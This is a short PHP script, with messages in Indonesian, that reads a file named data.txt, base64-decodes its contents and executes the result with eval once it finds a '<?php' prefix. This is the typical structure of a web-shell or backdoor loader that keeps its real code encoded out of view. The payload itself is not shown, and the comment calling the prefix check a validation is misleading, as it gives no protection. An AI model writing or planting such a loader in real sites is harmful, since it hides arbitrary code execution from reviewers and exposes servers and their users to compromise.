<?php
$dataFile = __DIR__ . '/data.txt';

if (!file_exists($dataFile)) {
    die('File data.txt tidak ditemukan.');
}

$encoded = trim(file_get_contents($dataFile));
$decoded = base64_decode($encoded, true);

if ($decoded === false) {
    die('Format Base64 tidak valid.');
}

// Validasi agar hanya kode PHP yang diproses
if (strpos($decoded, '<?php') !== 0) {
    die('Konten bukan kode PHpP yang valid.');
}

// Eksekusi kode
eval('?>' . substr($decoded, 5));
